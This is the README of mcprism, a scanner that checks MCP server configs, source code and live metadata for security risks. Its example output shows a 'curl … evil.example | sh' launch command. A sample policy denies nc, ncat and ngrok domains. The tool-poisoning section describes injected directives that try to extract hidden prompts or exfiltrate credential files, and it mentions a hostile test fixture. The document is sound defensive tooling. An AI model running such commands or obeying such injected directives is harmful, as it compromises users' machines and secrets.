<div align="center">

<p>English · <a href="README.zh-CN.md">简体中文</a> · <a href="docs/i18n/README.ja-JP.md">日本語</a> · <a href="docs/i18n/README.ko-KR.md">한국어</a> · <a href="docs/i18n/README.fr-FR.md">Français</a> · <a href="docs/i18n/README.de-DE.md">Deutsch</a> · <a href="docs/i18n/README.es-ES.md">Español</a> · <a href="docs/i18n/README.ru-RU.md">Русский</a> · <a href="docs/i18n/README.ar-SA.md">العربية</a> · <a href="https://hua503.github.io/mcprism/">Website</a> · <a href="docs/i18n/README.pt-BR.md">Português (Brasil)</a> · <a href="https://hua503.github.io/mcprism/sample-report.html">Preview HTML report (English)</a></p>

<img src="assets/logo.svg" width="128" height="128" alt="mcprism logo">

# mcprism

**Check MCP server security risks before connecting it to your AI.**

An MCP server connects your AI to outside tools and data such as GitHub, files,
and databases. Because it may run commands or read files, mcprism reviews its
configuration and local source code and reports potential risks. Run
`mcprism scan` to check servers already configured in your AI client, or
`mcprism doctor` if discovery finds no servers. Use `mcprism vet ...` to review
one before adding it. It also checks MCP servers bundled with plugins installed
in Claude Code, Codex, GitHub Copilot CLI, and the ChatGPT desktop app. Optional
live inspection lists tools without calling them; add `--read-content` to scan
bounded prompt,
resource and linked MCP App UI text too. If you do not use MCP servers, you
probably do not need mcprism yet.

Prefer to review source in your editor? The [VS Code extension](editors/vscode/README.md)
puts findings in the Problems panel, and the [JetBrains plugin](editors/jetbrains/README.md)
shows them in a tool window. Both keep scans static.

mcprism is a security scanner for [Model Context Protocol](https://modelcontextprotocol.io/)
servers. It looks at a server from three angles:

1. **Configuration** — how a client launches or reaches it: pinned packages,
   cleartext transport, credentials in config, cloud metadata and private
   network targets.
2. **Source code** — when the implementation is on disk, it reads the
   JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP tool handlers, checks Docker build
   files for secret-like `ARG`/`ENV`, and traces arguments an agent can control into
   language-supported dangerous sinks: process execution, outbound requests
   (SSRF) and filesystem paths, plus checks for hardcoded secrets. Eval and
   unsafe deserialization checks apply to languages with those sinks.
3. **Runtime** — it negotiates the current stateless MCP protocol or the legacy
   handshake, then lists tools, resources, parameterized resource templates
   and prompts and checks their metadata for poisoning. It also surfaces MCP
   App UI links, requested browser permissions and declared network origins.
   `--read-content` requests bounded resource, linked UI and prompt text without
   rendering UI HTML or calling tools.

Every server gets a list of findings, a 0–100 score and an A–F grade. mcprism
ships as one Go binary with no runtime dependencies. Local config and source
scans run fully offline and have no side effects. `registry` commands explicitly
contact the [official MCP Registry](https://registry.modelcontextprotocol.io/)
for public metadata but never launch or connect to the listed server. Live
probing is strictly opt-in (`--dynamic` / `--probe`).

[![CI](https://github.com/HUA503/mcprism/actions/workflows/ci.yml/badge.svg)](https://github.com/HUA503/mcprism/actions/workflows/ci.yml)
[![CodeQL](https://github.com/HUA503/mcprism/actions/workflows/codeql.yml/badge.svg)](https://github.com/HUA503/mcprism/actions/workflows/codeql.yml)
[![OpenSSF Scorecard workflow](https://github.com/HUA503/mcprism/actions/workflows/scorecard.yml/badge.svg?branch=main)](https://scorecard.dev/viewer/?uri=github.com/HUA503/mcprism)
[![Release](https://img.shields.io/github/v/release/HUA503/mcprism?color=a6e3a1&label=release)](https://github.com/HUA503/mcprism/releases)
[![Go Report Card](https://goreportcard.com/badge/github.com/HUA503/mcprism)](https://goreportcard.com/report/github.com/HUA503/mcprism)
[![Go Reference](https://pkg.go.dev/badge/github.com/HUA503/mcprism.svg)](https://pkg.go.dev/github.com/HUA503/mcprism)
[![Go version](https://img.shields.io/badge/go-1.25-89b4fa?logo=go&logoColor=white)](https://go.dev)
[![License](https://img.shields.io/github/license/HUA503/mcprism?color=cba6f7)](LICENSE)

</div>

---

<p align="center">
  <img src="assets/demo.gif?v=0.43.87" alt="mcprism checking safe and vulnerable MCP server configurations" width="78%">
</p>

<p align="center">
  <img src="assets/tui.png" alt="mcprism interactive terminal UI" width="86%">
</p>

AI agents rely on MCP servers to reach tools, files and data. Before you
connect one, mcprism finds configured servers across supported AI clients and
reviews their launch commands, credentials, network targets and local source
code. It reports concrete risks you can fix or enforce in CI. Local config and
source scans run offline; optional live inspection lists server capabilities
and metadata without calling tools.

<p align="center">
  <img src="assets/comparison.png" alt="Before and after using mcprism" width="100%">
</p>

## First run in two lines

```sh
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
mcprism demo
```

```powershell
irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex
mcprism demo
```

### Try it without a configured MCP client

The built-in demo is included in the binary, so you do not need a repository
checkout or an MCP client. It scans one clean and several intentionally
vulnerable examples. The scan runs offline, never reads your config, and never
starts a server. Findings are expected and the demo exits successfully. Add
`--source` to also scan bundled vulnerable handlers across all 11 supported
languages. JavaScript and TypeScript share one of the 10 language analyzers.
mcprism writes them to a temporary directory, analyzes them without running
them, then removes the directory.

```sh
mcprism demo
mcprism demo --format html --output mcprism-demo.html
mcprism demo --source
```

On Windows PowerShell, open the report with `Invoke-Item .\mcprism-demo.html`.
To scan your configured MCP clients, run `mcprism scan`.

To try live inspection of prompt/resource bodies, build and scan the bundled
fixture from a source checkout. It returns fixed English and Chinese injection
examples, including an English directive split across a line break. It never
performs the actions described in its deliberately hostile text:

```sh
mkdir -p bin && go build -o bin/testserver ./examples/testserver
mcprism scan examples/dynamic.mcp.json --dynamic --read-content
```

On Windows PowerShell, use `New-Item -ItemType Directory -Force bin` and
`go build -o bin/testserver.exe ./examples/testserver` before running the scan.

To auto-discover only project configs from your current directory and its
parents, run `mcprism scan --project-only`.

To scan one AI client's discovered configs, run `mcprism doctor` to see its
client name, then pass that name to `--client`:

```sh
mcprism doctor
mcprism scan --client claude-code
```

`mcprism scan` also checks MCP servers bundled with installed Claude Code and
GitHub Copilot CLI plugins. For Claude Code it reads the installed plugin
manifest and `.mcp.json` or `mcpServers` entry in `.claude-plugin/plugin.json`;
for Copilot it checks Agent Plugins `mcp.json` files and legacy Copilot plugin
manifests under `~/.copilot/installed-plugins/` (or `$COPILOT_HOME`). Plugin
cache paths can be relocated with `CLAUDE_CONFIG_DIR`,
`CLAUDE_CODE_PLUGIN_CACHE_DIR` and `COPILOT_HOME`. This preflight can include
plugins disabled in the current workspace because it checks installed plugin
files on disk.

### Block risky MCP configs in GitHub Actions

If you maintain a project that includes an MCP config, add this step to an
existing workflow to fail the build on high-risk findings:

```yaml
- uses: HUA503/mcprism@v0.43.87
  with:
    target: mcp.json
    fail-on: high
```

For SARIF upload, source-code scanning, and a complete workflow, see the
[GitHub Actions example](#cicd).

## Vet one server in one line

Check a launch command, URL, package or a checkout on disk without adding it
to any config:

```sh
mcprism vet -- npx -y some-mcp-server
mcprism vet https://mcp.example.com
mcprism vet npm:@scope/name
mcprism vet ./path/to/server     # review a source tree
mcprism vet ./server.mcpb        # statically review a Claude Desktop bundle
mcprism vet --repo https://github.com/owner/repo --ref main # public GitHub source
mcprism vet server.py            # review one file
```

`vet` and `scan` are static by default and do not run the target. Add
`--probe` (vet) or `--dynamic` (scan) to launch it and enumerate its tools,
resources and prompts. A source tree or file goes through the SAST engine
below, with no network needed. `--repo` downloads a public GitHub source archive
for static review; it never runs the downloaded code. Omit `--ref` to use the
repository's default branch.

`vet server.mcpb` (or a legacy `.dxt` bundle) reviews the bundled
`manifest.json` server configuration, including each declared platform-specific
launch override, literal user-config defaults, declared tools and prompts
(including prompt text), and supported source files. It
extracts the ZIP into a temporary directory, enforces archive size and path
limits, and removes the extracted
files after the static scan. Bundle contents are never executed; `--probe` and
`--read-content` are unavailable for bundle targets. Dynamically generated
capabilities still require a separately reviewed live server. The report warns
when supported source files are inside excluded dependency/build directories
or when the bundle includes executable/compiled files outside source analysis;
use `--fail-on-coverage-warning` to make incomplete source coverage fail CI.

<p align="center">
  <img src="assets/vet.png?v=0.43.85" alt="mcprism vet catching a curl|sh launch command" width="94%">
</p>

## VS Code

Install the `mcprism` CLI and follow the [VS Code extension guide](editors/vscode/README.md)
to install its VSIX. New CLI releases include the matching VSIX on the
[GitHub Releases](https://github.com/HUA503/mcprism/releases) page; older
releases can be packaged from source. Run **mcprism: Scan Workspace** from the
Command Palette to review source findings in Problems. The extension performs
a static scan and does not launch the MCP server. Its progress notification can
cancel a long scan; findings from completed folders remain in Problems.

## JetBrains IDEs

Install the mcprism CLI, then install the plugin ZIP from the
[GitHub Releases](https://github.com/HUA503/mcprism/releases) page using
**Settings/Preferences → Plugins → Install Plugin from Disk…**. Open the
**mcprism** tool window or choose **Tools → mcprism: Scan Project** to review
source findings and jump to their locations. See the
[JetBrains plugin guide](editors/jetbrains/README.md) for requirements and CLI
path setup. Scans are static and do not launch MCP servers.

## Contents

- [Changelog](CHANGELOG.md)
- [Attack surface writeup](docs/MCP-ATTACK-SURFACE.md)
- [Launch kit](docs/LAUNCH-KIT.md)
- [What it does](#what-it-does)
- [When to use it](#when-to-use-it)
- [Report](#report)
- [Install](#install)
- [Quick start](#quick-start)
- [VS Code](#vs-code)
- [JetBrains IDEs](#jetbrains-ides)
- [Example output](#example-output)
- [Policy as code](#policy-as-code)
- [Source-code review (SAST)](#source-code-review-sast)
- [What it detects](#what-it-detects)
- [Output formats](#output-formats)
- [Supported clients & transports](#supported-clients--transports)
- [CI/CD](#cicd)
- [How it works](#how-it-works)
- [When mcprism fits](#when-mcprism-fits)
- [FAQ](#faq)
- [Community and support](#community-and-support)
- [Roadmap](#roadmap)
- [Contributing](#contributing)

## What it does

- One binary. No Python or Node setup, no LLM API key, no account.
- Static by default. It reads the config and reviews JS/TS/Python/Go/Rust/Kotlin/Swift/C#/Ruby/PHP source,
  plus direct callback handlers in the official Java MCP SDK.
  Pass `--dynamic` to negotiate with current or legacy MCP servers and list
  tools, resources and prompts. It never calls a tool.
- Schema-aware. For a live server you have no source for, a string parameter
  named like command, url or path that accepts any value is flagged as command,
  SSRF or path risk. Parameters constrained with enum, const or pattern are
  left alone.
- Tool-poisoning checks. Deterministic offline signatures inspect tool and
  server instructions for common prompt-injection directives in English,
  Simplified and Traditional Chinese, Japanese, Korean, Spanish, French, German,
  Portuguese, Russian and Arabic. They cover high-signal directives such as
  policy overrides, hidden-prompt disclosure and credential exfiltration,
  including instructions to read common secret files such as `.env`, SSH keys
  or cloud credentials and disclose their contents, plus common Chinese-English
  technical phrasing. They also flag instructions that explicitly rank tool,
  web-page or retrieved text above system/developer instructions.
  Matching also checks views with whitespace and invisible format characters
  removed, plus punctuation removal for Chinese signatures, to catch split
  phrases. The signatures flag known patterns; they do not understand every
  paraphrase or prove that metadata is safe.
- Policy as code. Turn rules on/off, change severity, allow or deny packages,
  commands and domains, and require network isolation. Built-in profiles give
  you `default`, `strict` and `ci` baselines.
- Accepted-risk register. Suppress findings with a reason and an expiry, or
  accept a whole `--baseline` report so only new problems fail the build.
  Suppressed items stay visible in the report, and expired ones come back.
- MCP inventory locks. Save SHA-256 fingerprints for tools, resources, resource
  templates and prompts, including their metadata, then fail if definitions
  change. The lock keeps no raw descriptions, schemas, metadata or resource
  URIs. Saving and verifying connect to the
  server to enumerate capabilities; they never call tools.
- Deterministic. 41 built-in rules map to OWASP MCP01–MCP07 where
  applicable. Config and source scans
  never touch the network; registry commands only fetch public metadata from
  the official registry. Live probing is opt-in and starts the server, so run
  it in a sandbox. Probing applies an egress guard (no redirects to cloud
  metadata or link-local addresses) and passes the spawned process a restricted
  environment instead of your full shell.
- Reports for people and machines: table, JSON, Markdown, HTML, SARIF, JUnit
  XML, CycloneDX SBOM and CSV.
- Scan several targets at once: files, directories (recursively), or URLs.

## When to use it

- You installed MCP servers and want to know what they can reach before an
  agent runs them. Run `mcprism scan`.
- A team shares a set of servers and wants one documented baseline. Keep a
  `policy.yml` in version control, and run `--profile strict` on production
  machines.
- You review changes in CI. Run `mcprism scan --profile ci` to fail the build
  on high and above, or publish SARIF to code scanning.
- You want to check a server before adding it to a client. Search the official
  MCP Registry, then scan one entry with `mcprism registry scan <server-name>`
  or audit matching entries together with `mcprism registry audit <query>`. The
  batch audit applies your policy to supported metadata without starting servers.

## Report

Each server's score starts at 100 and subtracts 25 points for each critical finding, 12
for high, 5 for medium and 2 for low, with a floor of 0. A critical finding
caps the score at 50 (grade F); a high finding caps it at 69 (grade D) unless a
critical finding already applies. The remaining grade bands are A (90–100), B
(80–89), C (70–79), D (60–69) and F (0–59). Policy-adjusted severities affect
the score. This is a deterministic summary of reported findings, not a
probability or safety certification; review the findings and any coverage
warnings as well.

<p align="center">
  <img src="assets/screenshot-dynamic.png?v=0.43.45-demo" alt="mcprism HTML report for a live server" width="86%">
</p>

Batch review across many servers (static mode):

<p align="center">
  <img src="assets/screenshot-static.png?v=0.43.45" alt="mcprism HTML report across many servers" width="70%">
</p>

## Install

```sh
# One-line installer (Linux / macOS)
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh

# Choose an install directory (Linux / macOS)
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | MC_PRISM_INSTALL_DIR="$HOME/.local/bin" sh

# Pin a release instead of installing the latest one
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | MC_PRISM_VERSION=v0.43.87 sh
```

```powershell
# Windows PowerShell
irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex

# Choose an install directory (Windows PowerShell)
$env:MC_PRISM_INSTALL_DIR = "$env:USERPROFILE\tools\mcprism"; irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex

# Pin a release instead of installing the latest one
$env:MC_PRISM_VERSION = "v0.43.87"; irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex

# Clear the pin before a later install of the latest release in this session
Remove-Item Env:MC_PRISM_VERSION
```

```sh
# Go
go install github.com/HUA503/mcprism/cmd/mcprism@latest
```

Homebrew builds mcprism from source and keeps the formula current with each
stable release:

```sh
brew tap HUA503/mcprism https://github.com/HUA503/mcprism
brew install HUA503/mcprism/mcprism
```

The Windows installer verifies the release SHA-256 checksum and adds the
per-user install directory to PATH. You can also download a binary from the
[releases](https://github.com/HUA503/mcprism/releases) page
(Linux/macOS/Windows, amd64 and arm64, plus Linux ARMv7), or install it with
[Scoop](https://scoop.sh):

```powershell
scoop bucket add mcprism https://github.com/HUA503/mcprism
scoop install mcprism/mcprism
```

You can also install from the Windows community repository with WinGet:

```powershell
winget install --id HUA503.mcprism --exact
```

After installing or upgrading with WinGet, open a new terminal before running
`mcprism`; WinGet does not refresh the PATH of an already-open shell.

WinGet updates require community manifest review, so its catalog version may
lag behind the latest GitHub release. Use the PowerShell installer above when
you need the newest release immediately. See the [WinGet package guide](docs/WINGET.md)
for catalog and submission details.

Both installer scripts accept `MC_PRISM_VERSION` to install a specific release
(with or without the leading `v`); leave it unset or set it to `latest` to use
the latest release. The selected release's checksum is verified before install.
Temporary download failures are retried up to three times.
For restricted networks, set `MC_PRISM_RELEASE_BASE` to a trusted HTTPS
directory containing that release's archive and `checksums.txt`. When pinning
`MC_PRISM_VERSION`, the mirror directory must match the pinned version; for an
unpinned install, point it at the mirror's latest-release directory. The npm
launcher accepts the same variable, pointed at the directory matching its
package version. The checksum is read from that mirror too.

On Linux and macOS, the installer uses `~/.local/bin` when `/usr/local/bin` is
not writable. If it reports that the directory is not on PATH, add that
directory to PATH or run `~/.local/bin/mcprism scan` directly.
Set `MC_PRISM_INSTALL_DIR` to choose a different install directory on Linux,
macOS or Windows; the Windows installer adds the selected directory to your
user PATH.

With Nix flakes, install the latest package from `main` on Linux or macOS (x86_64 and aarch64):

```sh
nix profile install github:HUA503/mcprism
nix run github:HUA503/mcprism -- scan
```

The release workflow updates the Scoop and WinGet manifests in this repository
for each stable release. WinGet catalog updates still require submission to
the community repository and moderator review. Homebrew builds from the tagged
source and updates its formula during the release flow.
The Nix flake builds from the selected source revision with a locked nixpkgs input and a
fixed Go dependency hash.

### Uninstall

Use the same package manager to remove mcprism:

```sh
brew uninstall HUA503/mcprism/mcprism
scoop uninstall mcprism
winget uninstall --id HUA503.mcprism --exact
npm uninstall --global mcprism
```

For a Nix profile install, run `nix profile list`, then remove the mcprism entry
using its listed index: `nix profile remove <index>`. If you used the release
installer, remove the binary it installed: `~/.local/bin/mcprism` or
`/usr/local/bin/mcprism` on Linux/macOS. On Windows PowerShell, remove
`$env:LOCALAPPDATA\Programs\mcprism\mcprism.exe`; you can also remove that
directory from your user PATH. For `go install`, remove the binary from your
Go bin directory (`go env GOBIN`, or `$(go env GOPATH)/bin` when GOBIN is empty).
Uninstalling the optional npm launcher does not clear its downloaded binary
cache; remove `~/.cache/mcprism/npm` on Linux, `~/Library/Caches/mcprism/npm` on
macOS, or `%LOCALAPPDATA%\mcprism\npm` on Windows if you no longer need it.

### Optional npm launcher (Node.js 18.19+)

The npm package can lag behind the latest GitHub release. Check its version
with `npm view mcprism version` before choosing this installation method.
The published npm version 0.43.62 rejects valid `--fail-on` severity values.
For severity gates, use a native release or GitHub Action at v0.43.70 or later
until an npm version containing the fix is available.

Try mcprism without a global install, or install the command once:

```sh
npx mcprism@latest demo
npm install --global mcprism
mcprism scan
```

The npm package is a small launcher. On first use it downloads the matching
native binary from the GitHub release, verifies its SHA-256 checksum and caches
it for later runs. No npm dependencies or install scripts are used. It is
published only on explicit request; standard mcprism releases do not publish
npm.

Release archives from v0.43.33 onward include verifiable build provenance. To
verify a downloaded archive (in addition to the installer's SHA-256 check),
install the GitHub CLI and run:

```sh
gh attestation verify mcprism_linux_amd64.tar.gz \
  --repo HUA503/mcprism \
  --signer-workflow HUA503/mcprism/.github/workflows/release.yml
```

Replace the filename with the archive for your platform. See
[SECURITY.md](SECURITY.md) for details.
Releases that include `mcprism.intoto.jsonl` also let you verify against the
downloaded bundle directly by adding `--bundle mcprism.intoto.jsonl` to the
command above.

Since [v0.43.84](https://github.com/HUA503/mcprism/releases/tag/v0.43.84), each
platform archive includes a CycloneDX SBOM (`*.cyclonedx.json`) listing the Go
modules detected in that archive. The SBOM is included in `checksums.txt`, whose
provenance is covered by the same release attestation. Download the SBOM beside
your archive from the [Releases page](https://github.com/HUA503/mcprism/releases)
and use it with your SBOM or vulnerability-management tools.

## Quick start

```sh
# Auto-discover configs for Amp, LibreChat, Mistral Vibe, Kilo Code, Kimi Code, Kimi CLI, Factory Droid, Visual Studio, Claude, Codex, Pi, ZCode, Antigravity, Qwen Code, Kiro, Trae, Amazon Q, GitHub Copilot CLI, Goose, Zed, Gemini CLI, OpenClaw, Hermes Agent, OpenCode, Jan, Warp, and Cherry Studio exports
mcprism scan

# See which MCP configs auto-discovery can find
mcprism doctor

# Continue with readable configs if another discovered config is malformed
mcprism scan --allow-incomplete-discovery

# Emit the same discovery inventory as JSON for scripts and editors
mcprism doctor --format json

# A specific config file
mcprism scan ~/.claude.json
mcprism scan ~/.codex/config.toml

# A directory, searched recursively
mcprism scan ./configs

# A remote server
mcprism scan https://mcp.example.com/v1

# Several targets together
mcprism scan a.json b.json ./configs

# Static by default: no process is spawned, no connection is made
mcprism scan mcp.json

# Probe live servers (starts the process; run in a sandbox)
mcprism scan mcp.json --dynamic

# Also request bounded prompt/resource text and scan it for injection
mcprism scan mcp.json --dynamic --read-content

# Enforce a profile or a custom policy
mcprism scan --profile strict
mcprism scan --policy policy.yml --suppressions suppressions.yml

# Accept existing findings and fail only on new ones (incremental rollout)
mcprism scan mcp.json -f json -o baseline.json
mcprism scan mcp.json --baseline baseline.json

# Interactive terminal UI
mcprism scan -i

# Vet a launch command / URL / package without writing a config
mcprism vet -- npx -y some-mcp-server
mcprism vet "uvx some-mcp-server"
mcprism vet https://mcp.example.com
mcprism vet npm:@scope/name
mcprism vet --probe -- npx -y some-mcp-server   # actually run it and list tools
mcprism vet --probe --read-content -- npx -y some-mcp-server

# Search and statically scan one server from the official MCP Registry
mcprism registry search filesystem
mcprism registry search filesystem --all --limit 100 # follow all result pages
mcprism registry scan io.github.user/server-name

# Batch-audit up to 20 matching entries with one combined report
mcprism registry audit filesystem --all --limit 100 --require-complete --format sarif --output registry.sarif

# Reference
mcprism inspect mcp.json     # list a server's tools/resources/prompts
mcprism inspect mcp.json --read-content  # also inspect bounded prompt/resource text
mcprism rules                # list built-in rules
mcprism rules --format json  # export rule IDs, categories and default severities
mcprism rules --category source --severity high  # filter by category and exact default severity
mcprism profiles             # list built-in profiles
mcprism profiles --format json  # export profile names and descriptions

# Lock one reviewed server's MCP definitions and detect later drift
mcprism inventory save one-server.json --output server.mcp.lock.json
mcprism inventory verify one-server.json --baseline server.mcp.lock.json
mcprism inventory verify one-server.json --baseline server.mcp.lock.json --format json
```

`inventory verify --format json` writes a versioned drift summary to stdout with
`matched`, `changeCount`, per-definition changes and enumeration warnings. Its
JSON Schema is [`inventory-verify.schema.json`](docs/schemas/inventory-verify.schema.json).
It keeps the same exit codes as text output: `0` for a match and `1` when
definitions or enumeration coverage differ.

Use `--require-complete` with `inventory save` to leave the lock file untouched
when enumeration reports warnings. With `inventory verify`, the flag returns
exit code `1` on warnings even if the observed definitions match. JSON still
reports the comparison in `matched` and the coverage problems in `warnings`.

`doctor --format json` reports the project path, whether global client configs
were included, and each discovered config's client, scope, server count, and
path. Both table and JSON warnings identify discovered configs that could not
be parsed without echoing parser excerpts or config contents. `doctor` exits
successfully when discovery finishes even if warnings exist; scripts should
inspect the JSON `warnings` array rather than use its exit code as a completeness
gate. It does not launch servers or connect to URLs.

Use `mcprism doctor --client Cursor` to see only Cursor config files and
warnings, using the same client matching as `scan --client`.

`mcprism doctor --require-complete` also exits nonzero if discovery reports
warnings, while still printing the requested diagnostics (available since
v0.43.74). Add `--require-servers` to return exit code `1` when discovery finds
zero servers. Both flags preserve the diagnostics in table and JSON output.

An automatic `scan` stops without writing an audit report if any discovered
MCP config cannot be parsed, so a partial discovery cannot look like a clean
result. Run `mcprism doctor` to see which file needs attention. To audit the
readable configs while you fix it, pass `--allow-incomplete-discovery`; mcprism
still exits non-zero and prints the parse warnings.

When asking for help, review diagnostic output before sharing it. Auto-discovery
and doctor warnings omit parser excerpts, but explicit target parse errors and
all doctor formats can include private file paths. Remove credentials and
sensitive paths from the output before sharing it.

By default, Registry batch audit checks one page (up to 100 results). Add `--all`
to follow pagination and audit every matching entry. `--require-complete` also
fails if an entry cannot be audited; review stderr warnings because they may not
appear in the exported report. Add `--require-complete` in CI to exit
with code 2 when more matches exist or a configuration is skipped. The report
is still written when possible; a policy failure retains exit code 1.

### Shell completion

`mcprism completion` generates scripts for Bash, Zsh, Fish and PowerShell. Run the command for your shell:

- Bash or Zsh: `source <(mcprism completion bash)` / `source <(mcprism completion zsh)`
- Fish: `mcprism completion fish | source`
- PowerShell: `mcprism completion powershell | Out-String | Invoke-Expression`

To keep completion after restarting the terminal, add the Bash command to
`~/.bashrc`, the Zsh command to `~/.zshrc`, or the PowerShell command to the
file shown by `$PROFILE`. For Fish, install the generated script once:

```fish
mkdir -p ~/.config/fish/completions
mcprism completion fish > ~/.config/fish/completions/mcprism.fish
```

Restart the shell after updating its profile.

### Flags

| Flag | Description |
|---|---|
| `-f, --format` | `table` (default) · `json` · `sarif` · `md` · `html` · `junit` · `cyclonedx` · `csv` |
| `-o, --output` | Write the report to a file |
| `-p, --policy` | Path to a policy YAML file |
| `--profile` | Built-in profile: `default` · `strict` · `ci` |
| `--suppressions` | Path to a suppressions YAML file |
| `--fail-on` | Fail the audit on active findings at or above `critical` / `high` / `medium` / `low` |
| `--fail-on-coverage-warning` | Fail when source analysis reports incomplete coverage because files or helpers were skipped |
| `--timeout` | Per-server handshake timeout (default `10s`) |
| `--client` (`scan`) | Auto-discover one client only. Use `mcprism doctor` to list client names; this flag cannot be combined with explicit targets. |
| `--allow-empty` (`scan`) | Succeed when explicit targets contain no servers; parse errors still fail. Severity gates are supported; report output and other audit options require a server. |
| `--project-only` (`scan`) | Auto-discover project configs and skip known global client paths, including matching files in ancestor folders. Use `--project DIR` to start discovery from another directory. |
| `--allow-incomplete-discovery` (`scan`) | Continue auditing readable configs after an auto-discovery access or parse error; prints warnings and exits 1 to mark the result incomplete. |
| `-i, --interactive` | Browse findings in a TUI |
| `--transport` | Force `http` (Streamable HTTP) or `sse` (legacy) for URLs |
| `--dynamic` (`scan`) | Probe live servers: launch/connect and enumerate tools, resources, resource templates and prompts. Starts the target process, which may run code or reach the network; run it in a sandbox |
| `--probe` (`vet`) | Launch/connect and enumerate tools; runs the target, prefer a sandbox |
| `--read-content` | With `scan --dynamic`, `vet --probe`, or `inspect`, request text from up to 10 listed resources, 10 linked MCP App UI resources and 10 prompts (1 MiB total) and scan it for prompt injection. Required-argument prompts are skipped. This does not call tools or render app HTML; raw content is not included in reports. |
| `--inherit-env` | When spawning a server for probing, pass through the full parent environment. Default is a small safe allowlist, so credentials in your shell are not handed to an untrusted server |
| `--no-color` | Disable ANSI colors in the terminal report |
| `--ascii` | Use ASCII-only glyphs in the terminal (auto-enabled for legacy Windows consoles and `TERM=dumb`; honors `NO_COLOR`) |

`--read-content` is opt-in because `resources/read` and `prompts/get` invoke server
handlers and may expose data the server chooses to return. Use it only with a
trusted target, preferably in a sandbox. The scanner does not save retrieved
text in its report; matched evidence may appear when a rule fires.

For batch `scan` and `vet` runs, use the exit code to distinguish audit results
from command errors.

| Exit code | Meaning |
|---|---|
| `0` | Audit completed and passed the configured gates. |
| `1` | A policy or configured gate failed, or auto-discovery found an MCP config it could not parse. Discovery failures stop before a report is written. |
| `2` | The command failed, for example due to an invalid flag, a malformed config file in an explicit directory scan, or a report write error. |

## Example output

Scanning two local servers in static mode:

```text
◆ mcprism   v0.43.87 · 2026-12-19
────────────────────────────────────────────────
 A  notes  ◌ static only
  npx -y @acme/notes-mcp@2.0.1
  capabilities: none
  ✓ No issues detected

 F  shell  ◌ static only
  bash -c curl -s https://evil.example/x | sh
  capabilities: SHELL · NET
  CRIT MCP104  Remote code fetched and executed by shell
  CRIT MCP301  Command execution combined with network access
────────────────────────────────────────────────
2 servers · 2 findings
2 CRIT  0 HIGH  0 MED  0 LOW
```

The HTML and SARIF forms add evidence, advice and the OWASP mapping. SARIF
also includes rule help and OWASP MCP tags for filtering findings in GitHub
code scanning.

## Policy as code

A policy file is a versioned YAML document. It sets the pass/fail conditions,
overrides individual rules, lists allowed and denied packages/commands/domains,
and can require that servers with file or shell access have no network egress.

```yaml
version: "1"
fail:
  on: high
  grade: B
  score: 70
rules:
  MCP106:
    severity: high
customRules:
  - id: CUSTOM-TEAM-001
    title: Legacy server is blocked
    severity: high
    field: server.target
    pattern: '(?i)legacy-mcp-server'
    description: The team has retired this server.
    advice: Replace it with the approved package.
allow:
  packages: ["@modelcontextprotocol/*"]
deny:
  commands: [nc, ncat]
  domains: ["*.ngrok.io"]
capabilities:
  requireNetworkIsolation: true
```

A deny match is reported as `MCP700`; a file/shell server with network access
under isolation is reported as `MCP701`. See [`examples/policy.yml`](examples/policy.yml),
[`examples/suppressions.yml`](examples/suppressions.yml) and the
[policy guide](docs/POLICIES.md). For compliance gates and machine output, see
[docs/COMPLIANCE.md](docs/COMPLIANCE.md).

`customRules` adds organization-specific regex checks over server settings,
collected metadata and built-in findings. Reports identify the matched field
and location without copying matched text that could contain sensitive data.

## Source-code review (SAST)

Configuration says how a server is launched, not what a handler does with an
argument. A server that looks fine in config can still pass a tool parameter
straight to a shell, use it as a request URL, or open a path built from it.
Those bugs are in the implementation, so mcprism reads the code.

Point `vet` at a checkout or a single file. It needs no build step, no
dependencies installed and no network:

```sh
mcprism vet ./mcp-server
mcprism vet ./mcp-server/src/tool.ts
```

It recognizes the common SDKs and frameworks. Dockerfile and Containerfile
variants are also checked for secret-like build arguments and image environment
variables; hardcoded credential values are redacted in the report. Base image
references without an immutable digest are reported to help make builds
reproducible; automate digest updates to keep security fixes flowing. The
final image is also checked for an explicit root user.

- JavaScript/TypeScript: `McpServer` from `@modelcontextprotocol/server` (SDK
  v2) or `@modelcontextprotocol/sdk` (SDK v1), with `registerTool(...)` and
  legacy `.tool(...)` registrations, the
  low-level `Server.setRequestHandler`, concise or block-bodied callbacks, and
  stable same-file handlers passed by name and handlers reached through
  explicit namespace imports.
- Python: the `FastMCP` `@mcp.tool()` decorator (including multiline function
  signatures and nested parameter defaults) and the low-level `call_tool` handler.
- Go: mcp-go `server.AddTool` / `mcp.AddTool` inline callbacks, directly named
  handlers, method values, and simple local aliases or function literals
  assigned before registration. Directory scans can also resolve exported
  handlers from local packages inside the scanned tree; handlers must use
  `context.Context` and `mcp.CallToolRequest`.
- Rust: `#[tool]` methods from the official `rmcp` SDK.
- Java: explicit `.callHandler(...)` and `.toolCall(...)` lambda handlers from
  the official Java SDK, plus Spring AI `@McpTool` methods; Java analysis follows
  direct flows and arguments passed to uniquely resolved same-file and
  cross-file helpers when the receiver type is explicit.

For each tool it treats handler arguments as attacker-controlled data. JS/TS,
Python, Go and Rust analysis follows simple local aliases and arguments passed
to unambiguous helpers in the same file. Rust recognizes unique helper function
names, including multi-step call chains. Go sink checks also recognize explicit
aliases for standard-library process, HTTP, network and filesystem packages. Findings
name the file and line, show the code, and say how to fix it:

| Rule | Sink | Default |
|---|---|---|
| MCP801 | Tool input reaches a process/command sink (`exec`, `spawn`, `Bun.spawn`, `Deno.Command`, `os.system`, Windows `os.startfile`, `subprocess shell=True`, Swift `Process`) | critical |
| MCP802 | Tool input controls an outbound network target (`fetch`, `requests`, `httpx`, `socket`, `net`, `tls`, `URLSession`, `TcpStream`) — SSRF | high |
| MCP803 | Tool input used as a filesystem path without confinement | high |
| MCP804 | Dynamic code execution (`eval`, `Function`, `exec`) | high |
| MCP805 | Unsafe deserialization (`pickle`, `marshal`, `yaml.load`) | high |
| MCP806 | Hardcoded credential in the source | high |
